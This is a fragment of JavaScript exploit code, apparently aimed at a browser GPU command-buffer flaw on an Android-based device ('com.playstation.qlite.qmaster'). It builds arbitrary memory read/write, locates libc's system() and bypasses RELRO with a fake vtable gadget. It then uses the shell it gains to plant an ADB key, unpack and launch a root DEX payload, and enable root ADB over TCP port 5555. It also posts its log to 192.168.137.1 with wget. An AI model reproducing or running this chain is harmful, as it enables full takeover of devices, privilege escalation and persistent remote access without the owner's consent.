          var part = rawReadBytes((ringBase + arbBase + off) >>> 0,
                                  Math.min(0x4000, len - off));
          if (!part) return null;
          for (var i = 0; i < part.length; i++) out.push(part[i]);
        }
        return out;
      }
      var blkCache = {};
      function getBlock(base) {
        var key = base.toString(16);
        if (Object.prototype.hasOwnProperty.call(blkCache, key)) return blkCache[key];
        var d = absRead(base, 4096);
        if (d) blkCache[key] = d;
        return d;
      }
      function mget(addr, len) {
        var out = [];
        var cur = addr, rem = len;
        while (rem > 0) {
          var base = cur & ~0xfffn;
          var off = Number(cur - base);
          var blk = getBlock(base);
          if (!blk) return null;
          var take = Math.min(rem, 4096 - off);
          for (var i = 0; i < take; i++) out.push(blk[off + i]);
          cur += BigInt(take); rem -= take;
        }
        return out;
      }
      function bufU16(b, o) { return (b[o] | (b[o+1] << 8)) >>> 0; }
      function bufU32(b, o) {
        return (b[o] | (b[o+1] << 8) | (b[o+2] << 16) | (b[o+3] << 24)) >>> 0;
      }
      function bufU64(b, o) {
        var v = 0n;
        for (var i = 7; i >= 0; i--) v = (v << 8n) | BigInt(b[o + i] & 255);
        return v;
      }
      function ru16(a) { var b = mget(a, 2); return b ? bufU16(b, 0) : 0; }
      function ru32(a) { var b = mget(a, 4); return b ? bufU32(b, 0) : 0; }
      function ru64(a) { var b = mget(a, 8); return b ? bufU64(b, 0) : 0n; }
      function mcstr(addr, maxLen) {
        var b = mget(addr, maxLen);
        if (!b) return null;
        var s = "";
        for (var i = 0; i < b.length; i++) {
          if (b[i] === 0) break;
          s += String.fromCharCode(b[i]);
        }
        return s;
      }
      function elfOpen(base) {
        var hdr = mget(base, 64);
        if (!hdr || hdr[0] !== 0x7f || hdr[1] !== 0x45 ||
            hdr[2] !== 0x4c || hdr[3] !== 0x46 || hdr[4] !== 2) return null;
        var phoff = bufU64(hdr, 0x20);
        var phentsize = bufU16(hdr, 0x36), phnum = bufU16(hdr, 0x38);
        var ph = mget(base + phoff, phentsize * phnum);
        if (!ph) return null;
        var dynV = 0n, dynM = 0n, relroS = 0n, relroE = 0n, loads = [];
        for (var i = 0; i < phnum; i++) {
          var o = i * phentsize, t = bufU32(ph, o);
          var fl = bufU32(ph, o + 4);
          var fs = bufU64(ph, o + 32);
          var v = bufU64(ph, o + 16), m = bufU64(ph, o + 40);
          if (t === 1) loads.push({ v: v, m: m, fs: fs, fl: fl });
          if (t === 2) { dynV = v; dynM = m; }
          else if (t === 0x6474e552) {
            relroS = base + (v & ~0xfffn);
            relroE = base + ((v + m + 0xfffn) & ~0xfffn);
          }
        }
        if (!dynV) return null;
        var dyn = mget(base + dynV, Math.min(Number(dynM), 0x4000));
        if (!dyn) return null;
        var tags = {};
        for (var o2 = 0; o2 + 16 <= dyn.length; o2 += 16) {
          var tg = bufU64(dyn, o2), vl = bufU64(dyn, o2 + 8);
          if (tg === 0n) break;
          tags[tg.toString()] = vl;
        }
        function norm(v) {
          v = BigInt(v);
          if (v === 0n) return 0n;
          if (v >= base && v < base + 0x100000000n) return v;
          return base + v;
        }
        return {
          base: base, tags: tags,
          strtab: norm(tags['5'] || 0n), symtab: norm(tags['6'] || 0n),
          gnuhash: norm(tags['1879047925'] || 0n), hash: norm(tags['4'] || 0n),
          jmprel: norm(tags['23'] || 0n), pltrelsz: Number(tags['2'] || 0n),
          pltrel: Number(tags['20'] || 0n),
          rela: norm(tags['7'] || 0n), relasz: Number(tags['8'] || 0n),
          relaent: Number(tags['9'] || 24n),
          androidRela: tags['1610612753'] !== undefined,
          relroS: relroS, relroE: relroE, loads: loads
        };
      }
      function elfGnuSym(D, name) {
        if (!D.gnuhash) return -1;
        var gh = D.gnuhash, nb = ru32(gh), symoff = ru32(gh + 4n);
        var bloom = ru32(gh + 8n);
        if (!nb) return -1;
        var h = 5381 >>> 0;
        for (var i = 0; i < name.length; i++) h = ((h * 33) + name.charCodeAt(i)) >>> 0;
        var buckets = gh + 16n + BigInt(bloom) * 8n;
        var bucket = ru32(buckets + BigInt(h % nb) * 4n);
        if (bucket < symoff) return -1;
        var chains = buckets + BigInt(nb) * 4n;
        var idx = bucket;
        for (var g = 0; g < 40000; g++) {
          var cw = ru32(chains + BigInt(idx - symoff) * 4n);
          if (((cw | 1) >>> 0) === ((h | 1) >>> 0)) {
            var stn = ru32(D.symtab + BigInt(idx) * 24n);
            if (mcstr(D.strtab + BigInt(stn), 64) === name) return idx;
          }
          if (cw & 1) break;
          idx++;
        }
        return -1;
      }
      function elfScanRela(D, tbl, sz, outMap, seen) {
        if (!tbl || !sz) return;
        var n = Math.floor(sz / 24);
        for (var i = 0; i < n; i++) {
          var ro = tbl + BigInt(i * 24);
          var info = ru64(ro + 8n);
          var sym = Number(info >> 32n);
          var nm = seen[sym];
          if (nm === undefined) {
            var stn = ru32(D.symtab + BigInt(sym) * 24n);
            nm = mcstr(D.strtab + BigInt(stn), 48) || "";
            seen[sym] = nm;
          }
          if ((nm === "strlen" || nm === "__strlen_chk" || nm === "strcmp" ||
               nm === "memcpy") && outMap[nm] === undefined) {
            outMap[nm] = { sym: sym, got: D.base + ru64(ro),
                           type: Number(info & 0xffffffffn) };
          }
        }
      }

      var lu = elfOpen(cand.libBase);
      if (!lu) return { err: "LIBWEBVIEW_ELF_FAIL" };
      sync(tag + ".lu", "jmprel=0x" + lu.jmprel.toString(16) +
           "/" + lu.pltrelsz + " rela=0x" + lu.rela.toString(16) +
           "/" + lu.relasz + " relro=0x" + lu.relroS.toString(16) +
           "-0x" + lu.relroE.toString(16));
      var imports = Object.create(null), seenSyms = Object.create(null);
      elfScanRela(lu, lu.jmprel, lu.pltrelsz, imports, seenSyms);
      if (!imports["strlen"] && !imports["__strlen_chk"]) {
        elfScanRela(lu, lu.rela, lu.relasz, imports, seenSyms);
      }
      sync(tag + ".imp", "uniq=" + Object.keys(seenSyms).length + " found=" +
           Object.keys(imports).join(","));
      var symName = imports["strlen"] ? "strlen" :
                    (imports["__strlen_chk"] ? "__strlen_chk" : "");
      if (!symName) {
        return { err: "NO_STRLEN_IMPORT",
                 details: "jmprel=" + lu.jmprel.toString(16) + "/" +
                          lu.pltrelsz + " rela=" + lu.rela.toString(16) + "/" +
                          lu.relasz + " found=" + Object.keys(imports).join(",") };
      }
      var gotSlots = [];
      if (imports["strlen"]) gotSlots.push({ name: "strlen", got: imports["strlen"].got });
      if (imports["__strlen_chk"]) gotSlots.push({ name: "__strlen_chk", got: imports["__strlen_chk"].got });
      var gotAddr = imports[symName].got;
      var gotVal = ru64(gotAddr);
      var libcBase = 0n, libcUsedOff = 0n;
      var candOffs = symName === "strlen" ?
        [0x4bac0n, 0x4ba40n] : [0x7e724n];
      for (var ci = 0; ci < candOffs.length; ci++) {
        var cb = gotVal - candOffs[ci];
        if (cb > 0x100000000n && (cb & 0xfffn) === 0n) {
          var mb = mget(cb, 4);
          if (mb && mb[0] === 0x7f && mb[1] === 0x45 &&
              mb[2] === 0x4c && mb[3] === 0x46) {
            libcBase = cb; libcUsedOff = candOffs[ci]; break;
          }
        }
      }
      if (!libcBase) {
        return { err: "LIBC_BASE_FAIL",
                 details: "sym=" + symName + " got=0x" + gotAddr.toString(16) +
                          " val=0x" + gotVal.toString(16) };
      }
      var lc = elfOpen(libcBase);
      if (!lc) return { err: "LIBC_ELF_FAIL" };
      var sysIdx = elfGnuSym(lc, "system");
      if (sysIdx < 0) return { err: "SYSTEM_SYM_FAIL" };
      var sysVal = ru64(lc.symtab + BigInt(sysIdx) * 24n + 8n);
      var systemAddr = libcBase + sysVal;
      var gotInRelro = false;
      for (var gi = 0; gi < gotSlots.length; gi++) {
        if (lu.relroS !== 0n && gotSlots[gi].got >= lu.relroS &&
            gotSlots[gi].got < lu.relroE) gotInRelro = true;
      }
      var gsum = gotSlots.map(function (g) {
        return g.name + "@0x" + g.got.toString(16);
      }).join(",");
      sync(tag + ".elf2", "sym=" + symName + " got=" + gsum +
           " gotVal=0x" + gotVal.toString(16) +
           " libc=0x" + libcBase.toString(16) + "+0x" + libcUsedOff.toString(16) +
           " system=0x" + systemAddr.toString(16) +
           " relro=0x" + lu.relroS.toString(16) + "-0x" + lu.relroE.toString(16) +
           " inRelro=" + gotInRelro);
      if (gotInRelro) {
        /* ---------- RELRO bypass: relative-vtable tail-call to system ----------
           libc+0xba798 is the tail-call sequence inside __pthread_cleanup_pop:
             ldp x16, x8, [x0, #8]   ; fn = *(obj+8), arg = *(obj+16)
             mov x0, x8
             br  x16                 ; x30 stays the blr return address
           If the RenderbufferAttachment vptr is pointed at a fake relative
           vtable whose slot 5 (object_name) resolves to that sequence, the
           virtual call becomes system(cmd) in-place and returns to the GL
           command decoder exactly like object_name().  We find which FBO owns
           the leaked attachment by querying GL_FRAMEBUFFER_ATTACHMENT_OBJECT_NAME
           on every FBO created by the exploit, then restore the attachment. */
        function pSet64(arr, off, val) {
          var x = BigInt.asUintN(64, BigInt(val));
          for (var i = 0; i < 8; i++) {
            arr[off + i] = Number(x & 255n);
            x >>= 8n;
          }
        }
        function pAllZero(arr) {
          if (!arr) return false;
          for (var i = 0; i < arr.length; i++) if (arr[i] !== 0) return false;
          return true;
        }
        function pRel32(target, base) {
          var d = target - base;
          if (d < -2147483648n || d > 2147483647n) return -1;
          return Number(BigInt.asUintN(32, d)) >>> 0;
        }
        function pAbsWriteMany(base, items, tag2) {
          var entries = 6;
          for (var ii = 0; ii < items.length; ii++) {
            entries += 4 + Math.ceil(items[ii].bytes.length / 4);
          }
          var ctx = injectBlock(tag2 || "AWP", entries + 16,
            (function (base, items) {
              return function (c) {
                var b = new RawCmdBuf();
                b.setBucketDataImmediate(cand.cid, cand.helperOff + 8,
                                         u64bytes(base));
                for (var j = 0; j < items.length; j++) {
                  b.setBucketDataImmediate(helperId, items[j].off,
                                           items[j].bytes);
                }
                return b;
              };
            })(base, items), true);
          return !!ctx;
        }
        function pFindZeroScratch(D) {
          var best = null;
          for (var li = 0; li < D.loads.length; li++) {
            var ld = D.loads[li];
            if (!(ld.fl & 2) || ld.m <= ld.fs + 0x1000n) continue;
            var segS = D.base + ld.v, segE = D.base + ld.v + ld.m;
            /* require the BSS part we use to sit outside PT_GNU_RELRO */
            if (D.relroS !== 0n && segS < D.relroE && segE > D.relroS) {
              var bssS = D.base + ld.v + ld.fs;
              if (bssS < D.relroE) continue;
            }
            best = ld;
          }
          if (!best) return 0n;
          var bssStartOff = best.v + best.fs;
          var segEndOff = best.v + best.m;
          var candOff = (segEndOff - 0x8000n) & ~0xfffn;
          if (candOff < bssStartOff + 0x1000n) {
            candOff = (segEndOff - 0x2000n) & ~0xfffn;
          }
          for (var k = 0; k < 16; k++) {
            var off = candOff - BigInt(k) * 0x1000n;
            if (off < bssStartOff || off + 0x2000n > segEndOff) break;
            var probe = absRead(D.base + off, 0x2000);
            if (probe && pAllZero(probe)) return D.base + off;
          }
          return 0n;
        }

        /* Benign validation of GetFramebufferAttachmentParameteriv. */
        var fbResBase = (ringSize - 0x3800) >>> 0;
        var fbZeroLen = FBO_TOTAL * 8;
        var fbZ = [];
        for (var fzi = 0; fzi < fbZeroLen; fzi++) fbZ.push(0);
        if (!rawWriteBytes((ringBase + fbResBase) >>> 0, fbZ)) {
          return { err: "FB_ZERO_FAIL" };
        }
        var qtCtx = injectBlock(tag + "QT", 30, function (c) {
          var b = new RawCmdBuf();
          b.bindFramebuffer(GL_FRAMEBUFFER, fboBase);
          b.getFramebufferAttachmentParameteriv(GL_FRAMEBUFFER,
            GL_COLOR_ATTACHMENT0, 0x8CD1, ringId, fbResBase);
          return b;
        });
        var qtb = rawReadBytes((ringBase + fbResBase) >>> 0, 8);
        var qtSize = qtb ? rd32(qtb, 0) : 0;
        var qtVal = qtb ? rd32(qtb, 4) : 0;
        /* SizedResult<GLint>::size is in bytes (4 for one GLint). */
        sync(tag + ".qt", "size=" + qtSize + " val=0x" + hx8(qtVal) +
             " ge=" + (qtCtx ? qtCtx.glError : "?"));
        if (!qtCtx || qtSize !== 4) {
          return { err: "FBO_QUERY_BAD", details: "size=" + qtSize };
        }

        var gadgetAddr = libcBase + 0xba798n;
        var pScratch = pFindZeroScratch(lu);
        var pVtB = pScratch, pCmd = pScratch + 0x20n;
        var pMbox = pScratch + 0x800n;
        var relG = pScratch ? pRel32(gadgetAddr, pVtB) : -1;
        if (relG === -1) {
          pScratch = pFindZeroScratch(lc);
          pVtB = pScratch; pCmd = pScratch + 0x20n;
          pMbox = pScratch + 0x800n;
          relG = pScratch ? pRel32(gadgetAddr, pVtB) : -1;
        }
        if (!pScratch || relG === -1) {
          return { err: "PIVOT_NO_SCRATCH",
                   details: "libbase=0x" + cand.libBase.toString(16) +
                            " libc=0x" + libcBase.toString(16) };
        }
        var gb = absRead(gadgetAddr, 12);
        var gOk = !!(gb && rd32(gb, 0) === 0xa940a010 &&
                     rd32(gb, 4) === 0xaa0803e0 &&
                     rd32(gb, 8) === 0xd61f0200);
        var sb = absRead(systemAddr, 4);
        var sOk = !!(sb && rd32(sb, 0) === 0xd503233f);
        sync(tag + ".piv", "vt=0x" + pVtB.toString(16) +
             " cmd=0x" + pCmd.toString(16) +
             " rel=0x" + (relG >>> 0).toString(16) +
             " gadget=0x" + gadgetAddr.toString(16) +
             " gOk=" + gOk + " sysOk=" + sOk);
        if (!gOk || !sOk) {
          return { err: "PIVOT_VERIFY_FAIL",
                   details: "gOk=" + gOk + " sysOk=" + sOk };
        }

        /* Fake relative vtable: slot 5 (object_name) -> tail-call gadget. */
        var vtBytes = [];
        for (var vbi = 0; vbi < 0x18; vbi++) vtBytes.push(0);
        vtBytes[0x14] = relG & 255;
        vtBytes[0x15] = (relG >>> 8) & 255;
        vtBytes[0x16] = (relG >>> 16) & 255;
        vtBytes[0x17] = (relG >>> 24) & 255;
        var cmdText = "/system/bin/sleep 2";
        var cmdBytes = [];
        for (var cti = 0; cti < cmdText.length; cti++) {
          cmdBytes.push(cmdText.charCodeAt(cti));
        }
        cmdBytes.push(0);
        var swOk = pAbsWriteMany(pScratch,
          [{ off: 0, bytes: vtBytes }, { off: 0x20, bytes: cmdBytes }],
          tag + "P1");
        if (!swOk) return { err: "PIVOT_SCRATCH_WRITE" };
        var vr = absRead(pScratch + 0x14n, 4);
        var cr = absRead(pCmd, cmdBytes.length);
        var vOk = !!(vr && rd32(vr, 0) === (relG >>> 0));
        var cOk = !!cr && cr.length === cmdBytes.length;
        if (cOk) {
          for (var cci = 0; cci < cmdBytes.length; cci++) {
            if (cr[cci] !== cmdBytes[cci]) cOk = false;
          }
        }
        sync(tag + ".pw", "vOk=" + vOk + " cOk=" + cOk +
             " cmd=" + cmdText);
        if (!vOk || !cOk) return { err: "PIVOT_WRITE_VERIFY" };

        var pPabs = dAbs + BigInt(cand.vptrOff);
        var pOrig24 = absRead(pPabs, 24);
        if (!pOrig24) return { err: "PIVOT_P_READ" };
        var pOv = bufU64(pOrig24, 0);
        if (pOv !== cand.vptrVal &&
            pOv !== cand.libBase + 0x77f63cn &&
            pOv !== cand.libBase + 0x77f6acn) {
          return { err: "PIVOT_P_VPTR",
                   details: "vptr=0x" + pOv.toString(16) };
        }
        var pRb = bufU64(pOrig24, 16);
        sync(tag + ".pp", "p=0x" + pPabs.toString(16) +
             " vptr=0x" + pOv.toString(16) +
             " rb=0x" + pRb.toString(16) +
             " off=0x" + cand.vptrOff.toString(16) +
             " idx=" + cand.idx + " helperIdx=" + helperIdx);

        /* Diagnostic phases with the tail-call gadget:
           1) abs(0x4141) -> query result 0x4141 on the owning FBO (proves
              relative-vtable dispatch + gadget + clean return).
           2) sleep(2) -> ~2 s delay without fork/exec (proves arbitrary
              single-argument libc call).
           3) system("/system/bin/sleep 2") -> shell. */
        var absIdx = elfGnuSym(lc, "abs");
        var sleepIdx = elfGnuSym(lc, "sleep");
        if (absIdx < 0 || sleepIdx < 0) {
          return { err: "DIAG_SYM_FAIL",
                   details: "abs=" + absIdx + " sleep=" + sleepIdx };
        }
        var absAddr = libcBase + ru64(lc.symtab + BigInt(absIdx) * 24n + 8n);
        var sleepAddr = libcBase + ru64(lc.symtab + BigInt(sleepIdx) * 24n + 8n);
        var ab = absRead(absAddr, 4), slb = absRead(sleepAddr, 4);
        var abOk = !!(ab && rd32(ab, 0) === 0xd503245f);
        var slOk = !!(slb && rd32(slb, 0) === 0xd503233f);
        sync(tag + ".sym", "abs=0x" + absAddr.toString(16) + " ok=" + abOk +
             " sleep=0x" + sleepAddr.toString(16) + " ok=" + slOk);
        if (!abOk || !slOk) {
          return { err: "DIAG_SYM_BAD", details: "absOk=" + abOk +
                   " sleepOk=" + slOk };
        }

        function pWriteVictim(fnAddr, argVal, tag2) {
          var arr = [];
          for (var i = 0; i < 24; i++) arr.push(0);
          pSet64(arr, 0, pVtB);
          pSet64(arr, 8, fnAddr);
          pSet64(arr, 16, argVal);
          if (!pAbsWriteMany(pPabs, [{ off: 0, bytes: arr }], tag2)) return null;
          var back = absRead(pPabs, 24);
          if (!back || back.length !== 24) return null;
          for (var j = 0; j < 24; j++) if (back[j] !== arr[j]) return null;
          return arr;
        }
        function pRestoreVictim(tag2) {
          var rctx = injectBlock(tag2 || "PR", 32, function (c) {
            var b = new RawCmdBuf();
            b.setBucketDataImmediate(cand.cid, cand.helperOff + 8,
                                     u64bytes(pPabs));
            b.setBucketDataImmediate(helperId, 0, pOrig24);
            return b;
          }, true);
          var back = absRead(pPabs, 24);
          var ok = !!rctx && !!back && back.length === 24;
          if (ok) {
            for (var i = 0; i < 24; i++) {
              if (back[i] !== pOrig24[i]) ok = false;
            }
          }
          return ok;
        }

        /* ---------- Phase 1: abs(0x4141) across all FBOs ---------- */
        if (!rawWriteBytes((ringBase + fbResBase) >>> 0, fbZ)) {
          return { err: "FB_ZERO2_FAIL" };
        }
        if (!pWriteVictim(absAddr, 0x4141n, tag + "P2")) {
          return { err: "PIVOT_P_WRITE" };
        }
        var CHUNK = 40;
        for (var cf = 0; cf < FBO_TOTAL; cf += CHUNK) {
          var cn = Math.min(CHUNK, FBO_TOTAL - cf);
          var cctx = injectBlock(tag + "TR" + cf, cn * 9 + 20,
            (function (cf, cn) {
              return function (c) {
                var b = new RawCmdBuf();
                for (var k = 0; k < cn; k++) {
                  var fbi = cf + k;
                  b.bindFramebuffer(GL_FRAMEBUFFER, fboBase + fbi);
                  b.getFramebufferAttachmentParameteriv(GL_FRAMEBUFFER,
                    GL_COLOR_ATTACHMENT0, 0x8CD1, ringId,
                    fbResBase + fbi * 8);
                }
                return b;
              };
            })(cf, cn));
          if (!cctx) {
            pRestoreVictim(tag + "R1E");
            return { err: "PIVOT_QFAIL", details: "chunk=" + cf };
          }
        }
        var rtab = rawReadBytes((ringBase + fbResBase) >>> 0, FBO_TOTAL * 8);
        var foundFbi = -1, normalCnt = 0, foundCnt = 0;
        if (rtab && rtab.length === FBO_TOTAL * 8) {
          for (var ri2 = 0; ri2 < FBO_TOTAL; ri2++) {
            var rsz = rd32(rtab, ri2 * 8);
            var rval = rd32(rtab, ri2 * 8 + 4);
            if (rsz === 4 && rval === 0x4141) { foundFbi = ri2; foundCnt++; }
            else if (rsz === 4 && rval === 0x7301) normalCnt++;
          }
        }
        sync(tag + ".c1", "foundFbi=" + foundFbi + " foundCnt=" + foundCnt +
             " normal=" + normalCnt + " exp=" + (GROOM_N + cand.idx));
        var r1 = pRestoreVictim(tag + "R1");
        sync(tag + ".r1", "ok=" + r1);
        if (!r1) return { err: "PIVOT_RESTORE_FAIL" };
        if (foundFbi < 0) {
          return { err: "PIVOT_ABS_FAIL", details: "foundCnt=" + foundCnt +
                   " normal=" + normalCnt };
        }

        /* ---------- Stage-3 recon shell command channel ---------- */
        function runShellCmd(cmdText, tag2) {
          var cb = [];
          for (var i = 0; i < cmdText.length && i < 0x700; i++) {
            cb.push(cmdText.charCodeAt(i) & 255);
          }
          cb.push(0);
          if (cb.length > 0x780) return { err: "CMD_LEN" };
          var pNew = [];
          for (var j = 0; j < 24; j++) pNew.push(0);
          pSet64(pNew, 0, pVtB);
          pSet64(pNew, 8, systemAddr);
          pSet64(pNew, 16, pCmd);
          var resOff = (fbResBase + foundFbi * 8) >>> 0;
          if (!rawWriteBytes((ringBase + resOff) >>> 0,
                             [0, 0, 0, 0, 0, 0, 0, 0])) {
            return { err: "RES_ZERO" };
          }
          var entries = 6 + (4 + Math.ceil(cb.length / 4)) + 6 + 10 +
                        3 + 6 + 10;
          var t0 = Date.now();
          var ctx = injectBlock(tag2 || "SH", entries + 25,
            (function (cb, pNew, resOff) {
              return function (c) {
                var b = new RawCmdBuf();
                b.setBucketDataImmediate(cand.cid, cand.helperOff + 8,
                                         u64bytes(pCmd));
                b.setBucketDataImmediate(helperId, 0, cb);
                b.setBucketDataImmediate(cand.cid, cand.helperOff + 8,
                                         u64bytes(pPabs));
                b.setBucketDataImmediate(helperId, 0, pNew);
                b.bindFramebuffer(GL_FRAMEBUFFER, fboBase + foundFbi);
                b.getFramebufferAttachmentParameteriv(GL_FRAMEBUFFER,
                  GL_COLOR_ATTACHMENT0, 0x8CD1, ringId, resOff);
                b.setBucketDataImmediate(helperId, 0, pOrig24);
                return b;
              };
            })(cb, pNew, resOff), true);
          var dt = Date.now() - t0;
          if (!ctx) return { err: "SH_INJ", dt: dt };
          var res = rawReadBytes((ringBase + resOff) >>> 0, 8);
          var sz = res ? rd32(res, 0) : 0;
          var st = res ? rd32(res, 4) : 0;
          return { dt: dt, size: sz, status: st,
                   exit: (st >>> 8) & 255, sig: st & 0x7f };
        }
        var D = "/data/user/0/com.playstation.qlite.qmaster";
        var chk = runShellCmd("exit 0", tag + "CHK");
        if (chk.err || chk.exit !== 0) {
          return { err: "SHELL_CHANNEL", details: chk.err || ("exit=" + chk.exit) };
        }

        /* Read ro.build.display.id one character per shell exit status. */
        var fw = "";
        for (var fi = 1; fi <= 64; fi++) {
          var fr = runShellCmd(
            "c=$(getprop ro.build.display.id | cut -c" + fi +
            "); [ -n \"$c\" ] && exit $(printf '%d' \"'$c\") || exit 0",
            tag + "FW" + fi);
          if (!fr || fr.err || fr.exit === 0) break;
          fw += String.fromCharCode(fr.exit);
        }
        if (fw) sync("fw", fw);

        if (!rootB64 || !rootKey) return { err: "ROOT_ASSETS_MISSING" };

        var key = rootKey.replace(/[\r\n]+/g, "");
        var wrKey = runShellCmd(
          "printf '%s\\n' '" + key + "' > " + D + "/adbkey.pub", tag + "KEY");
        if (wrKey.err || wrKey.exit !== 0) {
          return { err: "KEY_WRITE", details: wrKey.err || ("exit=" + wrKey.exit) };
        }

        var clr = runShellCmd(
          "/system/bin/rm -f " + D + "/root_adb.b64 " + D +
          "/root_adb.dex.gz " + D + "/root_adb.dex", tag + "CLR");
        if (clr.err || clr.exit !== 0) {
          return { err: "CLEAN_FAIL", details: clr.err || ("exit=" + clr.exit) };
        }

        var pre = "printf '%s' '";
        var post = "' >> " + D + "/root_adb.b64";
        var maxChunk = 0x700 - pre.length - post.length - 1;
        var CH = 1500;
        if (CH > maxChunk) CH = maxChunk;
        for (var bi = 0; bi < rootB64.length; bi += CH) {
          var wr = runShellCmd(pre + rootB64.slice(bi, bi + CH) + post,
                               tag + "D" + (bi / CH));
          if (wr.err || wr.exit !== 0) {
            return { err: "DEX_WRITE_FAIL",
                     details: "off=" + bi + " " + (wr.err || ("exit=" + wr.exit)) };
          }
        }

        var unpack = runShellCmd(
          "/system/bin/base64 -d " + D + "/root_adb.b64 > " + D +
          "/root_adb.dex.gz; /system/bin/gzip -dc " + D +
          "/root_adb.dex.gz > " + D + "/root_adb.dex; /system/bin/rm -f " +
          D + "/root_adb.b64 " + D + "/root_adb.dex.gz", tag + "UNPACK");
        if (unpack.err || unpack.exit !== 0) {
          return { err: "DEX_UNPACK_FAIL",
                   details: unpack.err || ("exit=" + unpack.exit) };
        }

        var verify = runShellCmd(
          "test \"$(/system/bin/wc -c < " + D + "/root_adb.dex)\" = \"" +
          ROOT_DEX_SIZE + "\"", tag + "VERIFY");
        if (verify.err || verify.exit !== 0) {
          return { err: "DEX_VERIFY_FAIL",
                   details: verify.err || ("exit=" + verify.exit) };
        }
        sync("root.dex", "bytes=" + ROOT_DEX_SIZE + " key=" + key.length +
             " b64=" + rootB64.length);

        /* Write rc.sh BEFORE DEX launch — fork child (root) execs it */
        var rcLines = [
          "#!/system/bin/sh",
          "exec > " + D + "/rc_out.txt 2>&1",
          "echo RC_START",
          "id",
          "# Cgroup detach + OOM pin — prevent LMK kill",
          "echo $$ > /dev/cpuset/cgroup.procs 2>/dev/null",
          "echo -1000 > /proc/self/oom_score_adj 2>/dev/null",
          "echo CGROUP_DONE",
          "# ADB key",
          "mkdir -p /data/misc/adb",
          'printf "%s\\n" "' + key + '" > /data/misc/adb/adb_keys',
          "chown 1000:2000 /data/misc/adb/adb_keys",
          "chmod 640 /data/misc/adb/adb_keys",
          "chcon u:object_r:adb_keys_file:s0 /data/misc/adb/adb_keys",
          "echo KEY_DONE",
          "# Enable ADB",
          "settings put global adb_enabled 1 2>/dev/null",
          "echo ADB_EN=$?",
          "# Re-arm adbd AFTER the ro.debuggable=1 patch (if any)",
          "echo -n u:r:adbd:s0 > /proc/self/attr/current",
          "setprop service.adb.tcp.port 5555; echo PORT=$?",
          "setprop service.adb.root 1; echo ROOT=$?",
          "echo -n u:r:usbd:s0 > /proc/self/attr/current",
          "setprop ctl.restart adbd; echo CTL=$?",
          "sleep 1",
          "echo SVC=$(getprop init.svc.adbd)",
          "echo RC_DONE"
        ];
        var rcWrite = "/system/bin/toybox printf '%s\\n'";
        for (var ri = 0; ri < rcLines.length; ri++)
          rcWrite += " '" + rcLines[ri].replace(/'/g, "'\\''") + "'";
        rcWrite += " > " + D + "/rc.sh; chmod 755 " + D + "/rc.sh";
        var rcRes = runShellCmd(rcWrite, tag + "RC");
        sync("root.rc", "wrote=" + (rcRes ? (rcRes.exit + "_" + rcRes.size) : "null"));

        /* Launch DEX — stage2 patches cred, forks root child to exec rc.sh */
        var launch = runShellCmd(
          "D=" + D + "; cd $D; export CLASSPATH=$D/root_adb.dex " +
          "ANDROID_ROOT=/system ANDROID_DATA=/data; " +
          "/system/bin/rm -f $D/rb.log; " +
          "/system/bin/nohup /system/bin/app_process64 /system/bin RootAdb run " +
          "</dev/null >$D/rb.log 2>&1 &",
          tag + "RUN");
        if (launch.err || launch.exit !== 0) {
          return { err: "ROOT_LAUNCH_FAIL",
                   details: launch.err || ("exit=" + launch.exit) };
        }
        /* Poll: wait for DEX stage2, check markers via grep (exit codes only) */
        runShellCmd("sleep 14", tag + "W");
        var mS2 = runShellCmd("grep -q S2 " + D + "/rb.log 2>/dev/null", tag + "MS");
        var mUID = runShellCmd("grep -q 'UID 00000000' " + D + "/rb.log 2>/dev/null", tag + "MU");
        var mUID2 = runShellCmd("grep -q 'UID ' " + D + "/rb.log 2>/dev/null", tag + "MU2");
        var mC2 = runShellCmd("grep -q C2 " + D + "/rb.log 2>/dev/null", tag + "MC2");
        var mC3 = runShellCmd("grep -q C3 " + D + "/rb.log 2>/dev/null", tag + "MC3");
        var mOK = runShellCmd("grep -q OK " + D + "/rb.log 2>/dev/null", tag + "MOK");
        var mFK = runShellCmd("grep -q FK " + D + "/rb.log 2>/dev/null", tag + "MFK");
        var mNF = runShellCmd("grep -q NF " + D + "/rb.log 2>/dev/null", tag + "MNF");
        var mE = runShellCmd("grep -q '^E' " + D + "/rb.log 2>/dev/null", tag + "ME");
        var mSID = runShellCmd("grep -q SID " + D + "/rb.log 2>/dev/null", tag + "MI");
        var mAB = runShellCmd("grep -q AB " + D + "/rb.log 2>/dev/null", tag + "MA");
        var mDN = runShellCmd("grep -q DN " + D + "/rb.log 2>/dev/null", tag + "MD");
        var mCH = runShellCmd("grep -q '^CH$' " + D + "/rb.log 2>/dev/null", tag + "MCH");
        var mXE = runShellCmd("grep -q '^XE' " + D + "/rb.log 2>/dev/null", tag + "MXE");
        var mXENOENT = runShellCmd("grep -q '^XE00000002' " + D + "/rb.log 2>/dev/null", tag + "XE2");
        var mXENOEXEC = runShellCmd("grep -q '^XE00000008' " + D + "/rb.log 2>/dev/null", tag + "XE8");
        var mXEEACCES = runShellCmd("grep -q '^XE0000000d' " + D + "/rb.log 2>/dev/null", tag + "XED");
        var mXEEPERM = runShellCmd("grep -q '^XE00000001' " + D + "/rb.log 2>/dev/null", tag + "XE1");
        var mXEFAULT = runShellCmd("grep -q '^XE0000000e' " + D + "/rb.log 2>/dev/null", tag + "XEE");
        var mXEINVAL = runShellCmd("grep -q '^XE00000016' " + D + "/rb.log 2>/dev/null", tag + "XE16");
        var mXENOMEM = runShellCmd("grep -q '^XE0000000c' " + D + "/rb.log 2>/dev/null", tag + "XEC");
        var mXAGAIN = runShellCmd("grep -q '^XE0000000b' " + D + "/rb.log 2>/dev/null", tag + "XEB");
        var mJSUID = runShellCmd("test $(id -u) -eq 0", tag + "JU");
        runShellCmd("wget -q --post-file=" + D + "/rb.log http://192.168.137.1:80/rb 2>/dev/null", tag + "WX");
        var pRC = runShellCmd("test -s " + D + "/rc_out.txt", tag + "PR");
        var pRCR = runShellCmd("test -r " + D + "/rc_out.txt", tag + "PRR");
        var pRCF = runShellCmd("grep -q '^R$' " + D + "/rc_out.txt 2>/dev/null", tag + "PF");
        var pRC0 = runShellCmd("grep -q 'uid=0' " + D + "/rc_out.txt 2>/dev/null", tag + "P0");
        var pRCP = runShellCmd("grep -q '[0-9]' " + D + "/rc_out.txt 2>/dev/null", tag + "PN");
        var pRCA = runShellCmd("grep -i 'adbd\\|permission\\|denied\\|error' " + D + "/rc_out.txt 2>/dev/null", tag + "PA");
        var pRCK = runShellCmd("grep -q '^k0' " + D + "/rc_out.txt 2>/dev/null", tag + "PK");
